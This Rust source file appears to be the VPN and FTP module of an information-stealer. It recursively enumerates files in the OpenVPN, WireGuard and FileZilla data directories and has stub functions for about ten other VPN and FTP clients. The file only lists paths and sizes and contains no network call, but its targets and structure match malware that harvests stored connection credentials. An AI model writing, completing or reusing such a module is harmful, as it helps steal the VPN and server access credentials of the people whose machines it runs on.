// src/modules/vpn_ftp.rs
use serde_json::{json, Value};
use std::fs;

fn scan_dir(root: &str) -> Value {
    let mut out = vec![];
    fn walk(dir: &std::path::Path, out: &mut Vec<Value>) {
        if let Ok(rd) = fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() { walk(&p, out); }
                else if let Ok(d) = fs::read(&p) {
                    out.push(json!({"path": p.to_string_lossy(), "size": d.len()}));
                }
            }
        }
    }
    walk(std::path::Path::new(root), &mut out);
    json!({"files": out})
}

pub fn openvpn() -> Value {
    let base = dirs::data_dir().map(|p| p.join("OpenVPN"));
    match base { Some(p) if p.is_dir() => scan_dir(&p.to_string_lossy()), _ => json!({"files": []}) }
}
pub fn wireguard() -> Value {
    let base = dirs::data_dir().map(|p| p.join("WireGuard"));
    match base { Some(p) if p.is_dir() => scan_dir(&p.to_string_lossy()), _ => json!({"files": []}) }
}
pub fn proton() -> Value { json!({"files": []}) }
pub fn nord() -> Value { json!({"files": []}) }
pub fn express() -> Value { json!({"files": []}) }
pub fn surfshark() -> Value { json!({"files": []}) }
pub fn mullvad() -> Value { json!({"files": []}) }
pub fn filezilla() -> Value {
    let base = dirs::data_dir().map(|p| p.join("FileZilla"));
    match base { Some(p) if p.is_dir() => scan_dir(&p.to_string_lossy()), _ => json!({"files": []}) }
}
pub fn winscp() -> Value { json!({"files": []}) }
pub fn coreftp() -> Value { json!({"files": []}) }
pub fn smartftp() -> Value { json!({"files": []}) }
pub fn cyberduck() -> Value { json!({"files": []}) }
pub fn flashfxp() -> Value { json!({"files": []}) }
pub fn vpn_all() -> Value { json!({"openvpn": openvpn(), "wireguard": wireguard()}) }
pub fn ftp_all() -> Value { json!({"filezilla": filezilla()}) }
